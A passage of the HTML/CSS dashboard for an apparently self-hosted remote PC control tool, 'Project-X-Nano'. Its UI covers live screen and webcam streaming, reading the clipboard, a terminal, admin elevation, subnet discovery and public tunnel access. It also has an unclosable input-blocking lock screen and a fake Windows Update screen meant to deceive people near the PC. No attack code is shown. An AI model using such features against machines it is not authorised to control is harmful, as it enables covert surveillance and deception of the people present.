  background: var(--green);
  box-shadow: 0 0 12px var(--green);
  display: inline-block;
  animation: pulse-ring 2s cubic-bezier(0.4, 0, 0.6, 1) infinite;
}
@keyframes pulse-ring {
  0%, 100% { opacity: 1; transform: scale(1); }
  50% { opacity: 0.45; transform: scale(0.8); }
}

.header-actions {
  display: flex;
  align-items: center;
  gap: 8px;
  flex-wrap: wrap;
  justify-content: flex-end;
}
.pill-select {
  background: var(--surface-card);
  border: 1px solid var(--border-card);
  color: var(--text-main);
  padding: 6px 10px;
  border-radius: 12px;
  font-size: 12px;
  font-weight: 600;
  cursor: pointer;
  outline: none;
  transition: all 0.2s ease;
}
.pill-select:hover, .pill-select:focus {
  border-color: var(--accent);
  box-shadow: 0 0 0 2px var(--accent-glow);
}

/* Reconnection Banner */
#reconnectBanner {
  display: none;
  position: sticky;
  top: 10px;
  z-index: 9998;
  background: rgba(245, 158, 11, 0.95);
  backdrop-filter: blur(12px);
  color: #000;
  padding: 9px 18px;
  border-radius: 14px;
  font-weight: 700;
  font-size: 13px;
  text-align: center;
  box-shadow: 0 6px 20px rgba(0,0,0,0.4);
  margin-bottom: 12px;
  animation: pulse-ring 1.5s infinite;
}

/* ==========================================================================
   NAVIGATION TABS
   ========================================================================== */
.nav-tabs {
  display: flex;
  gap: 8px;
  overflow-x: auto;
  padding: 4px 2px 12px;
  margin-bottom: 16px;
  scrollbar-width: none;
  -webkit-overflow-scrolling: touch;
}
.nav-tabs::-webkit-scrollbar { display: none; }
.nav-tab {
  flex: 0 0 auto;
  background: var(--surface-card);
  backdrop-filter: blur(14px);
  border: 1px solid var(--border-card);
  color: var(--text-muted);
  padding: 9px 16px;
  border-radius: 14px;
  font-size: 13px;
  font-weight: 600;
  cursor: pointer;
  transition: all 0.2s cubic-bezier(0.4, 0, 0.2, 1);
  white-space: nowrap;
  display: inline-flex;
  align-items: center;
  gap: 6px;
}
.nav-tab:hover {
  background: var(--surface-card-hover);
  color: var(--text-main);
  border-color: var(--border-card-hover);
}
.nav-tab.active {
  background: var(--accent-gradient);
  border-color: transparent;
  color: #ffffff;
  box-shadow: 0 4px 16px var(--accent-glow);
}

/* ==========================================================================
   CARDS & GRIDS
   ========================================================================== */
.card {
  background: var(--surface-card);
  backdrop-filter: blur(16px);
  border: 1px solid var(--border-card);
  border-radius: 18px;
  padding: 18px;
  margin-bottom: 16px;
  box-shadow: 0 10px 30px -6px rgba(0,0,0,0.5);
  transition: border-color 0.25s ease, box-shadow 0.25s ease;
}
.card:hover {
  border-color: var(--border-card-hover);
}
.card h2 {
  font-size: 13px;
  font-weight: 700;
  letter-spacing: 0.06em;
  text-transform: uppercase;
  color: var(--text-muted);
  margin: 0 0 14px;
  display: flex;
  align-items: center;
  justify-content: space-between;
}
.card h2 span { display: inline-flex; align-items: center; gap: 8px; }

.grid {
  display: grid;
  grid-template-columns: repeat(3, 1fr);
  gap: 10px;
}
.grid-2 {
  display: grid;
  grid-template-columns: repeat(2, 1fr);
  gap: 16px;
}
.grid-4 {
  display: grid;
  grid-template-columns: repeat(4, 1fr);
  gap: 12px;
}
@media (max-width: 768px) {
  .grid-2, .grid-4 { grid-template-columns: 1fr; }
  .grid { grid-template-columns: repeat(2, 1fr); }
  .card { padding: 14px; border-radius: 15px; }
}

/* ==========================================================================
   BUTTONS, INPUTS & CONTROLS
   ========================================================================== */
button, .btn {
  font: inherit;
  font-family: var(--font-sans);
  border-radius: 12px;
  border: 1px solid var(--btn-border);
  padding: 10px 14px;
  background: var(--btn-bg);
  color: var(--text-main);
  font-weight: 600;
  font-size: 13px;
  cursor: pointer;
  transition: all 0.15s cubic-bezier(0.4, 0, 0.2, 1);
  display: inline-flex;
  align-items: center;
  justify-content: center;
  gap: 7px;
  text-decoration: none;
  user-select: none;
}
button:hover, .btn:hover {
  background: var(--btn-bg-hover);
  border-color: rgba(255,255,255,0.2);
  transform: translateY(-1px);
}
button:active, .btn:active {
  transform: translateY(1px) scale(0.98);
}
button.acc, .btn.acc {
  background: var(--accent-gradient);
  border-color: transparent;
  color: #fff;
  box-shadow: 0 4px 14px var(--accent-glow);
}
button.acc:hover, .btn.acc:hover {
  filter: brightness(1.12);
}
button.red, .btn.red {
  background: var(--red-bg);
  color: var(--red);
  border-color: rgba(239, 68, 68, 0.3);
}
button.red:hover, .btn.red:hover {
  background: rgba(239, 68, 68, 0.25);
}
button.green, .btn.green {
  background: var(--green-bg);
  color: var(--green);
  border-color: rgba(16, 185, 129, 0.3);
}

input, textarea, select {
  font: inherit;
  font-family: var(--font-sans);
  width: 100%;
  background: var(--surface-inset);
  border: 1px solid var(--border-card);
  border-radius: 12px;
  padding: 10px 14px;
  color: var(--text-main);
  outline: none;
  font-size: 13px;
  transition: border-color 0.2s ease, box-shadow 0.2s ease;
}
input:focus, textarea:focus, select:focus {
  border-color: var(--accent);
  box-shadow: 0 0 0 3px var(--accent-glow);
}
.row {
  display: flex;
  gap: 10px;
  margin-top: 10px;
  align-items: center;
}
.row > * { flex: 1; }

/* Sliders */
input[type=range] {
  -webkit-appearance: none;
  appearance: none;
  background: var(--btn-bg);
  height: 8px;
  border-radius: 6px;
  padding: 0;
  cursor: pointer;
  border: none;
}
input[type=range]::-webkit-slider-thumb {
  -webkit-appearance: none;
  appearance: none;
  width: 22px;
  height: 22px;
  border-radius: 50%;
  background: var(--accent);
  box-shadow: 0 2px 10px var(--accent-glow);
  cursor: pointer;
  transition: transform 0.1s ease;
}
input[type=range]::-webkit-slider-thumb:hover {
  transform: scale(1.15);
}

/* ==========================================================================
   METRICS & HARDWARE GAUGES
   ========================================================================== */
.stat-box {
  background: var(--surface-inset);
  border: 1px solid var(--border-card);
  border-radius: 14px;
  padding: 12px 14px;
  margin-bottom: 10px;
}
.stat-header {
  display: flex;
  justify-content: space-between;
  font-size: 12px;
  font-weight: 700;
  color: var(--text-muted);
  margin-bottom: 8px;
}
.stat-header span:last-child {
  color: var(--text-main);
  font-family: var(--font-mono);
}
.bar {
  height: 8px;
  background: var(--btn-bg);
  border-radius: 6px;
  overflow: hidden;
}
.bar > i {
  display: block;
  height: 100%;
  background: var(--accent-gradient);
  border-radius: 6px;
  transition: width 0.4s ease;
}
.bar-ram > i { background: linear-gradient(90deg, #8b5cf6, #ec4899); }
.bar-disk > i { background: linear-gradient(90deg, #10b981, #06b6d4); }

.proc {
  display: flex;
  justify-content: space-between;
  align-items: center;
  padding: 9px 12px;
  background: var(--surface-inset);
  border: 1px solid var(--border-card);
  border-radius: 12px;
  margin-bottom: 6px;
  font-size: 13px;
  transition: border-color 0.15s ease;
}
.proc:hover { border-color: var(--border-card-hover); }

.badge {
  font-size: 11px;
  padding: 3px 8px;
  border-radius: 8px;
  font-weight: 700;
  letter-spacing: 0.02em;
}
.badge-green { background: var(--green-bg); color: var(--green); border: 1px solid rgba(16, 185, 129, 0.25); }
.badge-red { background: var(--red-bg); color: var(--red); border: 1px solid rgba(239, 68, 68, 0.25); }

/* Host server banner pill */
.server-pill {
  display: inline-flex;
  align-items: center;
  gap: 8px;
  background: var(--surface-inset);
  border: 1px solid var(--border-card);
  padding: 6px 12px;
  border-radius: 12px;
  font-size: 12px;
  font-family: var(--font-mono);
  color: var(--accent);
}

/* Toast Alerts */
#toast {
  position: fixed;
  bottom: 24px;
  left: 50%;
  transform: translateX(-50%);
  background: rgba(15, 23, 42, 0.96);
  backdrop-filter: blur(16px);
  border: 1px solid var(--border-card-hover);
  color: #fff;
  padding: 10px 22px;
  border-radius: 40px;
  font-size: 13px;
  font-weight: 600;
  box-shadow: 0 12px 36px rgba(0,0,0,0.6);
  display: none;
  z-index: 9999;
}

/* ==========================================================================
   IMMERSIVE FULLSCREEN CONTAINER FOR SCREEN STREAM
   ========================================================================== */
.screen-wrapper {
  position: relative;
  background: #000;
  border-radius: 14px;
  overflow: hidden;
  border: 1px solid var(--border-card);
  min-height: 200px;
  display: flex;
  align-items: center;
  justify-content: center;
}
.screen-wrapper:fullscreen {
  width: 100vw;
  height: 100vh;
  border-radius: 0;
  border: none;
  display: flex;
  align-items: center;
  justify-content: center;
  background: #000;
}
.screen-wrapper:fullscreen img {
  width: 100%;
  height: 100%;
  object-fit: contain;
  margin: 0;
}
.screen-overlay-bar {
  position: absolute;
  top: 12px;
  left: 50%;
  transform: translateX(-50%);
  background: rgba(15, 23, 42, 0.88);
  backdrop-filter: blur(14px);
  border: 1px solid rgba(255,255,255,0.15);
  border-radius: 30px;
  padding: 6px 14px;
  display: flex;
  gap: 8px;
  align-items: center;
  z-index: 100;
  opacity: 0.95;
  transition: opacity 0.3s ease;
  box-shadow: 0 8px 24px rgba(0,0,0,0.5);
}
.screen-wrapper:fullscreen .screen-overlay-bar {
  opacity: 0;
}
.screen-wrapper:fullscreen:hover .screen-overlay-bar {
  opacity: 1;
}

img { width: 100%; border-radius: 12px; margin-top: 8px; display: block; }

/* ==========================================================================
   ENHANCED MODERN MOTION & GLASSMORPHISM UPGRADES
   ========================================================================== */
@keyframes fadeInUp {
  from { opacity: 0; transform: translateY(14px) scale(0.99); }
  to { opacity: 1; transform: translateY(0) scale(1); }
}

@keyframes pulseGlowRing {
  0% { box-shadow: 0 0 0 0 rgba(59, 130, 246, 0.45); }
  70% { box-shadow: 0 0 0 10px rgba(59, 130, 246, 0); }
  100% { box-shadow: 0 0 0 0 rgba(59, 130, 246, 0); }
}

@keyframes floatSoft {
  0%, 100% { transform: translateY(0); }
  50% { transform: translateY(-4px); }
}

@keyframes gradientShift {
  0% { background-position: 0% 50%; }
  50% { background-position: 100% 50%; }
  100% { background-position: 0% 50%; }
}

.tab-content {
  animation: fadeInUp 0.32s cubic-bezier(0.16, 1, 0.3, 1) forwards;
}

.card {
  transition: transform 0.28s cubic-bezier(0.16, 1, 0.3, 1), box-shadow 0.28s cubic-bezier(0.16, 1, 0.3, 1), border-color 0.28s ease !important;
}

.card:hover {
  border-color: var(--border-card-hover) !important;
  box-shadow: 0 16px 36px -8px rgba(0, 0, 0, 0.65), 0 0 24px -4px rgba(59, 130, 246, 0.12) !important;
}

.stat-box {
  transition: transform 0.22s ease, border-color 0.22s ease, box-shadow 0.22s ease;
}

.stat-box:hover {
  transform: translateY(-2px);
  border-color: var(--border-card-hover);
  box-shadow: 0 6px 18px -4px rgba(0,0,0,0.4);
}

button, .btn {
  position: relative;
  overflow: hidden;
  transition: all 0.2s cubic-bezier(0.4, 0, 0.2, 1) !important;
}

button:hover, .btn:hover {
  transform: translateY(-1.5px);
  filter: brightness(1.08);
}

button:active, .btn:active {
  transform: translateY(1px) scale(0.98);
}

button.acc, .btn.acc {
  background-size: 200% 200%;
  animation: gradientShift 6s ease infinite;
}

.nav-tab {
  transition: all 0.22s cubic-bezier(0.16, 1, 0.3, 1) !important;
}

.nav-tab:hover {
  transform: translateY(-1px);
  color: var(--text-main) !important;
  border-color: var(--border-card-hover) !important;
}

.nav-tab.active {
  transform: translateY(-1px);
  box-shadow: 0 6px 20px -2px var(--accent-glow) !important;
}

.pulse-dot {
  animation: pulseGlowRing 2s infinite !important;
}

.brand-badge {
  background: var(--accent-gradient);
  background-size: 200% 200%;
  animation: gradientShift 8s ease infinite;
  box-shadow: 0 2px 10px var(--accent-glow);
}

#login {
  animation: fadeInUp 0.4s cubic-bezier(0.16, 1, 0.3, 1) forwards;
}

.server-pill {
  transition: background 0.2s ease, border-color 0.2s ease;
}

.server-pill:hover {
  border-color: var(--accent);
}
</style></head><body>

<!-- Connection Reconnect Banner -->
<div id="reconnectBanner">🔄 Reconnecting to Host PC Server...</div>

<!-- Login Modal -->
<div id="login" class="card" style="display:none;max-width:420px;margin:70px auto;text-align:center;box-shadow:0 12px 40px rgba(0,0,0,0.6)">
  <div style="margin-bottom:20px">
    <div style="width:64px;height:64px;margin:0 auto 12px;display:flex;align-items:center;justify-content:center;background:linear-gradient(135deg, #06b6d4, #3b82f6);border-radius:18px;box-shadow:0 8px 24px rgba(6,182,212,0.3)">
      <span style="font-size:32px">⚡</span>
    </div>
    <h1 style="font-size:24px;margin:0;font-weight:800;letter-spacing:-0.5px">Project-X-Nano</h1>
    <p style="color:var(--text-muted);font-size:13px;margin:6px 0 0">Dedicated Host Controller &amp; Fleet Hub</p>
  </div>
  
  <div style="text-align:left;margin-bottom:6px;font-size:12px;font-weight:700;color:var(--text-muted)">
    🔑 MASTER PASSWORD
  </div>
  <input id="pw" type="password" placeholder="Enter Master Password" style="margin-bottom:14px;font-size:15px">

  <div style="display:flex;align-items:center;justify-content:space-between;margin-bottom:16px;font-size:12px;color:var(--text-muted)">
    <label for="chkRemember" style="display:flex;align-items:center;gap:8px;cursor:pointer">
      <input type="checkbox" id="chkRemember" checked style="width:auto;margin:0;cursor:pointer">
      <span>Remember &amp; Auto-Connect</span>
    </label>
    <span style="font-size:11px;color:var(--text-hint)">30-day token</span>
  </div>
  
  <button id="btnLoginSubmit" class="acc" style="width:100%;height:46px;font-size:15px;font-weight:700" onclick="login()">⚡ Connect to PC</button>

  <div style="margin-top:18px;display:flex;justify-content:center;gap:12px">
    <a href="/download/apk" style="color:var(--accent);font-size:12px;text-decoration:none;display:inline-flex;align-items:center;gap:6px">
      <span>📱</span> Download Android Controller APK
    </a>
  </div>
</div>

<!-- Main Application -->
<div id="main" style="display:none">
  <!-- Top App Header -->
  <header class="app-header">
    <div class="app-brand">
      <img src="/favicon.png" style="width:28px;height:28px;border-radius:8px;vertical-align:middle" alt="Logo">
      <span id="host">Project-X-Nano</span>
      <span class="brand-badge">NANO HOST</span>
      <span id="adminBadge" class="brand-badge" style="display:none;background:rgba(239,68,68,0.2);color:#ef4444;border:1px solid #ef4444">ADMIN ELEVATED</span>
    </div>
    
    <div class="header-actions">
      <!-- Admin Elevation Action -->
      <button id="btnRequestAdmin" onclick="requestAdminElevation()" class="btn" style="padding:6px 11px;font-size:12px;background:rgba(239,68,68,0.15);border:1px solid rgba(239,68,68,0.4);color:#fca5a5" title="Elevate Host with Windows Administrator Privileges">
        <span>🛡️ Run as Admin</span>
      </button>
      <!-- Quick Theme Switcher in Header -->
      <select class="pill-select" id="themePickerHeader" onchange="setTheme(this.value)">
        <option value="cyber">⚡ Cyber Dark</option>
        <option value="oled">🖤 OLED Black</option>
        <option value="synthwave">🔮 Synthwave</option>
        <option value="matrix">💻 Matrix Green</option>
        <option value="nord">❄ Arctic Nord</option>
        <option value="crimson">🩸 Crimson Red</option>
      </select>

      <!-- Fullscreen Dashboard Button -->
      <button onclick="toggleDashboardFullscreen()" class="btn" style="padding:6px 11px;font-size:12px" title="Toggle Fullscreen Dashboard">
        <span id="fsIcon">⛶</span> Fullscreen
      </button>

      <a href="/download/apk" class="btn" style="padding:6px 11px;font-size:12px">
        <span>📱</span> APK
      </a>
      
      <span class="pulse-dot"></span>
      <span style="font-size:12px;color:var(--green);font-weight:700">ONLINE</span>
      <button style="padding:6px 11px;font-size:12px" onclick="logout()">Log out</button>
    </div>
  </header>

  <!-- Navigation Tabs -->
  <nav class="nav-tabs">
    <button class="nav-tab active" onclick="showTab('overview', this)">📊 Overview</button>
    <button class="nav-tab" onclick="showTab('server', this)">🖥️ Host Backend</button>
    <button class="nav-tab" onclick="showTab('fleet', this)">👥 Fleet (<span id="tabFleetCount">1</span>)</button>
    <button class="nav-tab" onclick="showTab('devices', this)">📱 Devices (<span id="tabDeviceCount">0</span>)</button>
    <button class="nav-tab" onclick="showTab('screen', this)">📺 Live Screen &amp; Cam</button>
    <button class="nav-tab" onclick="showTab('controls', this)">🎮 Remote Controls</button>
    <button class="nav-tab" onclick="showTab('procs', this)">⚡ Processes</button>
    <button class="nav-tab" onclick="showTab('ports', this)">🌐 Ports</button>
    <button class="nav-tab" onclick="showTab('services', this)">⚙️ Services</button>
    <button class="nav-tab" onclick="showTab('files', this)">📁 Files &amp; Drives</button>
    <button class="nav-tab" onclick="showTab('terminal', this)">💻 Terminal</button>
    <button class="nav-tab" onclick="showTab('security', this)">🛡️ Security &amp; Audit</button>
  </nav>

  <!-- 1. OVERVIEW TAB -->
  <div id="tab-overview" class="tab-content">
    <div class="grid-2">
      <!-- System Telemetry -->
      <div class="card">
        <h2>⚡ System Health</h2>
        <div class="stat-box">
          <div class="stat-header"><span>CPU Load</span><span id="cpuT">0%</span></div>
          <div class="bar"><i id="cpu" style="width:0%"></i></div>
        </div>
        <div class="stat-box">
          <div class="stat-header"><span>Memory Usage</span><span id="ramT">0%</span></div>
          <div class="bar bar-ram"><i id="ram" style="width:0%"></i></div>
        </div>
        <div class="stat-box">
          <div class="stat-header"><span>Disk Space</span><span id="diskT">0%</span></div>
          <div class="bar bar-disk"><i id="disk" style="width:0%"></i></div>
        </div>
        <div style="display:flex;justify-content:space-between;font-size:12px;color:var(--text-muted);margin-top:10px">
          <span id="osT">Windows</span>
          <span id="batT">🔋 Checking…</span>
        </div>
      </div>
      <!-- Quick Commands -->
      <div class="card">
        <h2>⚡ Quick Commands</h2>
        <div class="grid" id="cmds"></div>
        <pre id="cmdout" style="white-space:pre-wrap;font-size:11px;font-family:var(--font-mono);color:var(--text-muted);background:var(--surface-inset);border:1px solid var(--border-card);border-radius:12px;padding:10px;max-height:140px;overflow:auto;margin:10px 0 0"></pre>
      </div>
    </div>
    <!-- App Launchers & Web -->
    <div class="card">
      <h2>🚀 App Launchers &amp; Web Navigation</h2>
      <div class="row" style="margin-bottom:12px">
        <input id="url" placeholder="Open website on PC (e.g. youtube.com)">
        <button class="acc" onclick="openUrl()" style="flex:0 0 120px">🌐 Open Link</button>
      </div>
      <div class="grid" id="apps"></div>
    </div>
    <!-- On-screen Message -->
    <div class="card">
      <h2>💬 Push Message to PC Screen</h2>
      <div class="row">
        <input id="msg" placeholder="Display message banner on PC screen…">
        <button class="acc" onclick="sendMsg()" style="flex:0 0 130px">Send Message</button>
      </div>
    </div>
  </div>

  <!-- 2. HOST BACKEND SERVER TAB -->
  <div id="tab-server" class="tab-content" style="display:none">
    <div class="card">
      <h2>
        <span>🖥️ Host Backend Server Configuration</span>
        <span class="badge badge-green">RUNNING AS BACKEND</span>
      </h2>
      <p style="color:var(--text-muted);font-size:13px;margin:0 0 14px">
        Your PC is operating as the central master server for Project-X-Nano. Connect to this PC from your phone, laptop, or tablet.
      </p>

      <div class="grid-2" style="margin-bottom:16px">
        <div class="stat-box">
          <div class="stat-header"><span>Local Network Access (Wi-Fi)</span></div>
          <div style="display:flex;justify-content:space-between;align-items:center;margin-top:6px">
            <span class="server-pill" id="srvLanUrl">http://...:8765</span>
            <button class="btn" style="padding:4px 10px;font-size:11px" onclick="copyText($('srvLanUrl').textContent)">📋 Copy</button>
          </div>
          <small style="color:var(--text-muted);display:block;margin-top:6px">Open this URL in your phone browser when connected to same Wi-Fi.</small>
        </div>

        <div class="stat-box">
          <div class="stat-header"><span>Localhost Loopback</span></div>
          <div style="display:flex;justify-content:space-between;align-items:center;margin-top:6px">
            <span class="server-pill" id="srvLoopbackUrl">http://127.0.0.1:8765</span>
            <button class="btn" style="padding:4px 10px;font-size:11px" onclick="copyText('http://127.0.0.1:8765')">📋 Copy</button>
          </div>
          <small style="color:var(--text-muted);display:block;margin-top:6px">Direct local access on this host PC.</small>
        </div>
      </div>

      <div class="stat-box" style="margin-bottom:16px">
        <div class="stat-header"><span>Public Internet Tunnel Access (Cloudflare Tunnel)</span></div>
        <div style="display:flex;justify-content:space-between;align-items:center;margin-top:6px">
          <span class="server-pill" id="srvTunnelUrl" style="word-break:break-all">Checking public tunnel...</span>
          <button class="btn acc" style="padding:4px 10px;font-size:11px" onclick="copyText($('srvTunnelUrl').textContent)">📋 Copy Link</button>
        </div>
        <small style="color:var(--text-muted);display:block;margin-top:6px">Use this link to access your PC securely from anywhere in the world without port forwarding.</small>
      </div>

      <div class="row">
        <button id="autoB" onclick="autoTog()">🚀 Start Backend with PC: Checking…</button>
        <button onclick="askNotif()">🔔 Enable Notifications</button>
      </div>
    </div>
  </div>

  <!-- 3. FLEET TAB -->
  <div id="tab-fleet" class="tab-content" style="display:none">
    <div class="card">
      <h2>
        <span>👥 Multi-PC Fleet Manager</span>
        <span id="fleetCount" class="badge badge-green">1 Active Node</span>
      </h2>
      <div class="row" style="margin-bottom:12px">
        <input id="fleetSearch" placeholder="🔍 Search fleet (by hostname, IP, or group)…" oninput="filterFleet()">
        <button onclick="fleetRefresh()" style="flex:0 0 100px">🔄 Refresh</button>
        <button class="acc" onclick="$('fleetAddBox').style.display=$('fleetAddBox').style.display==='none'?'block':'none'" style="flex:0 0 90px">➕ Add PC</button>
      </div>
      
      <div id="fleetAddBox" style="display:none;background:var(--surface-inset);padding:14px;border-radius:14px;margin-bottom:12px;border:1px solid var(--border-card)">
        <div style="font-weight:700;margin-bottom:10px">Register Remote Node</div>
        <input id="fAddName" placeholder="PC Name (e.g. Gaming PC, Office Laptop)" style="margin-bottom:8px">
        <input id="fAddUrl" placeholder="Node URL (e.g. http://192.168.1.50:8765 or Tailscale IP)" style="margin-bottom:8px">
        <div class="row">
          <button class="acc" onclick="addFleetNode()">Save Node</button>
          <button onclick="$('fleetAddBox').style.display='none'">Cancel</button>
        </div>
      </div>
      <div id="fleetList" style="display:flex;flex-direction:column;gap:8px;max-height:360px;overflow-y:auto"></div>
      <div class="row" style="margin-top:14px">
        <button onclick="autoAddDiscovered()">⚡ Auto-Register Discovered</button>
        <button class="red" onclick="broadcastFleet('lock')">🔒 Emergency Lock All</button>
        <button class="red" onclick="broadcastFleet('sleep')">🌙 Sleep All</button>
      </div>
    </div>
    <!-- Discovered LAN Devices -->
    <div class="card">
      <h2>
        <span>📡 Local Subnet Discovery</span>
        <button onclick="discover()" style="padding:4px 10px;font-size:12px">🔍 Scan Subnet</button>
      </h2>
      <div id="devList" class="stat" style="flex-direction:column;gap:6px">Scanning subnet for Project-X-Nano nodes…</div>
    </div>
  </div>

  <!-- MULTI-DEVICE MANAGER TAB -->
  <div id="tab-devices" class="tab-content" style="display:none">
    <div class="card">
      <h2>
        <span>📱 Multi-Device Controller &amp; Sessions</span>
        <button class="acc" style="padding:4px 10px;font-size:12px" onclick="$('devAddBox').style.display=$('devAddBox').style.display==='none'?'block':'none'">➕ Register Device</button>
      </h2>
      <p style="color:var(--text-muted);font-size:13px;margin:0 0 14px">
        Manage and switch between multiple remote devices and phones connected to this PC. Sensitive actions require password verification.
      </p>

      <div id="devAddBox" style="display:none;background:var(--surface-inset);padding:14px;border-radius:14px;margin-bottom:14px;border:1px solid var(--border-card)">
        <div style="font-weight:700;margin-bottom:10px">Register New Device / Controller</div>
        <input id="newDevName" placeholder="Device Name (e.g. Pixel 8, iPad Pro, Work Laptop)" style="margin-bottom:8px">
        <input id="newDevHost" placeholder="Device IP / Hostname / Tailscale IP (e.g. 192.168.1.105)" style="margin-bottom:8px">
        <div class="row">
          <button class="acc" onclick="saveNewDevice()">Save Device</button>
          <button onclick="$('devAddBox').style.display='none'">Cancel</button>
        </div>
      </div>

      <div id="activeDevicesTable" style="display:flex;flex-direction:column;gap:10px;max-height:420px;overflow-y:auto"></div>
    </div>
  </div>

  <!-- 4. SCREEN & CAMERA TAB -->
  <div id="tab-screen" class="tab-content" style="display:none">
    <!-- Live Desktop Screen -->
    <div class="card">
      <h2>
        <span>🖥️ Live Desktop Screen</span>
        <span id="screenStatusBadge" class="badge badge-green" style="display:none">LIVE STREAM (30+ FPS)</span>
      </h2>
      <div class="row" style="margin-bottom:12px">
        <button id="liveB" class="acc" onclick="toggleScreenStream()">▶ Start Live Stream</button>
        <button onclick="shot()">📸 Single Snapshot</button>
        <button id="tapB" onclick="toggleTap()">🎯 Tap-to-Click: OFF</button>
        <button class="btn" onclick="toggleStreamFullscreen()">⛶ Immersive Fullscreen</button>
      </div>

      <!-- Container with Fullscreen capability -->
      <div id="screenContainer" class="screen-wrapper">
        <div class="screen-overlay-bar" id="streamOverlayBar" style="display:none">
          <button class="btn" style="padding:4px 9px;font-size:11px" onclick="toggleTap()" id="fsTapBtn">🎯 Tap: OFF</button>
          <button class="btn" style="padding:4px 9px;font-size:11px" onclick="shot()">📸 Snap</button>
          <button class="btn red" style="padding:4px 9px;font-size:11px" onclick="toggleStreamFullscreen()">✕ Exit Fullscreen</button>
        </div>
        <img id="shot" style="display:none;cursor:crosshair;box-shadow:0 6px 20px rgba(0,0,0,0.5)">
      </div>
    </div>

    <!-- Live Webcam Feed -->
    <div class="card">
      <h2>
        <span>📹 Remote Camera Feed</span>
        <span id="camStatusBadge" class="badge badge-green" style="display:none">CAMERA LIVE</span>
      </h2>
      <div class="row">
        <button id="camB" class="acc" onclick="toggleCamStream()">📹 Start Live Camera</button>
        <button onclick="camShot()">📷 Single Snapshot</button>
      </div>
      <img id="camimg" style="display:none;box-shadow:0 6px 20px rgba(0,0,0,0.5)" onerror="toast('⚠ Webcam stream unavailable')">
    </div>

    <!-- Audio & Speech Alerts -->
    <div class="card">
      <h2>🔊 Audio &amp; Room Alerts</h2>
      <div class="row">
        <button onclick="sound('beep')">🔔 Play Alert Chime</button>
        <button class="red" onclick="sound('alarm')">🚨 Find My PC Siren</button>
      </div>
      <div class="row">
        <input id="say" placeholder="Type text to make the PC speak out loud…">
        <button class="acc" onclick="speak()" style="flex:0 0 110px">🗣 Speak</button>
      </div>
    </div>
  </div>

  <!-- 5. CONTROLS TAB -->
  <div id="tab-controls" class="tab-content" style="display:none">
    <!-- THEME CUSTOMIZATION CARD IN REMOTE SECTION -->
    


    <!-- BI-DIRECTIONAL CLIPBOARD SYNC -->
    <div class="card">
      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px">
        <h2 style="margin:0">📋 Bi-Directional Clipboard Sync</h2>
        <button class="btn acc" style="padding:4px 10px;font-size:11px" onclick="pullClipboard()">⬇ Read PC Clipboard</button>
      </div>
      <p style="color:var(--text-muted);font-size:13px;margin:0 0 10px">
        Copy and paste text, code snippets, tokens, or URLs directly between your phone/laptop and the remote PC.
      </p>
      <textarea id="clipText" rows="3" placeholder="Type or paste text here to push to the remote PC clipboard…" style="width:100%;box-sizing:border-box;margin-bottom:10px;font-family:var(--font-mono);font-size:12px"></textarea>
      <div class="row" style="gap:8px">
        <button class="btn acc" style="flex:1" onclick="pushClipboard()">⬆ Push to PC Clipboard</button>
        <button class="btn" style="flex:1" onclick="copyLocalClip()">📄 Copy to Phone/Browser</button>
      </div>
    </div>

    <!-- MATRIX SCREEN LOCK CONTROLLER -->
    <div class="card" style="border:1px solid rgba(0,255,102,0.35);background:linear-gradient(135deg,rgba(0,10,3,0.8) 0%,rgba(0,40,15,0.3) 100%)">
      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px">
        <h2 style="margin:0;color:#00ff66">⚡ Matrix Stealth Lock ("PROJECT X")</h2>
        <span id="matrixBadge" style="padding:4px 10px;border-radius:20px;font-size:11px;font-weight:700;background:rgba(100,116,139,0.3);color:var(--text-muted)">IDLE</span>
      </div>
      <p style="color:var(--text-muted);font-size:13px;margin:0 0 14px">
        Turns the entire PC screen pitch black with an animated green digital rain Matrix theme and glowing <b>PROJECT X</b> text. Unclosable and blocks input on the physical PC.
      </p>
      <div class="row" style="gap:10px">
        <button id="btnMatrixStart" class="btn acc" style="flex:1;font-weight:700;background:linear-gradient(135deg,#059669,#10b981)" onclick="toggleMatrixLock(true)">
          🔒 Lock PC with Matrix Screen
        </button>
        <button id="btnMatrixStop" class="btn red" style="flex:1;font-weight:700;display:none" onclick="toggleMatrixLock(false)">
          🔓 Unlock / Dismiss Matrix Screen
        </button>
      </div>
      <div style="margin-top:10px;font-size:11px;color:var(--text-muted)">
        💡 <b>Host Keyboard Bypass:</b> Type <code>mexxz</code> on the physical keyboard to unlock immediately.
      </div>
    </div>

    <!-- FAKE WINDOWS UPDATE CONTROLLER -->
    <div class="card" style="border:1px solid rgba(59,130,246,0.35);background:linear-gradient(135deg,rgba(15,23,42,0.7) 0%,rgba(30,58,138,0.25) 100%)">
      <div style="display:flex;justify-content:space-between;align-items:center;margin-bottom:8px">
        <h2 style="margin:0">🛡️ Remote Anti-Tamper &amp; Fake Windows Update</h2>
        <span id="fakeUpdateBadge" style="padding:4px 10px;border-radius:20px;font-size:11px;font-weight:700;background:rgba(100,116,139,0.3);color:var(--text-muted)">IDLE</span>
      </div>
      <p style="color:var(--text-muted);font-size:13px;margin:0 0 14px">
        Launches an authentic, animated full-screen Windows Update loading screen on the PC. Anyone in the room will think the PC is installing Windows updates and won't touch it.
      </p>
      <div class="row" style="gap:10px">
        <button id="btnFakeStart" class="btn acc" style="flex:1;font-weight:700;background:linear-gradient(135deg,#2563eb,#1d4ed8)" onclick="toggleFakeUpdate(true)">
          🚨 Launch Fake Update Screen
        </button>
        <button id="btnFakeStop" class="btn red" style="flex:1;font-weight:700;display:none" onclick="toggleFakeUpdate(false)">
          ⏹ Stop &amp; Dismiss Fake Screen
        </button>
      </div>
      <div style="margin-top:10px;font-size:11px;color:var(--text-muted)">
        💡 <b>Secret Host Bypass:</b> Typing <code>mexxz</code> on the physical keyboard of the PC will also immediately exit the fake update screen.
      </div>
    </div>

    <div class="card">
      <h2>🎨 Remote Dashboard Theme &amp; Styling</h2>
      <div class="row">
        <div style="flex:1">
          <label style="font-size:12px;color:var(--text-muted);display:block;margin-bottom:6px">Select Dashboard Theme:</label>
          <select id="themePickerRemote" onchange="setTheme(this.value)">
            <option value="cyber">⚡ Cyber Dark (Default Modern)</option>
            <option value="oled">🖤 OLED Pitch Black (High Contrast)</option>
            <option value="synthwave">🔮 Neon Synthwave (Magenta/Violet)</option>
            <option value="matrix">💻 Emerald Matrix (Hacker Green)</option>
            <option value="nord">❄ Arctic Nord (Glacial Blue)</option>
            <option value="crimson">🩸 Crimson Red (Stealth Blood)</option>
          </select>
        </div>
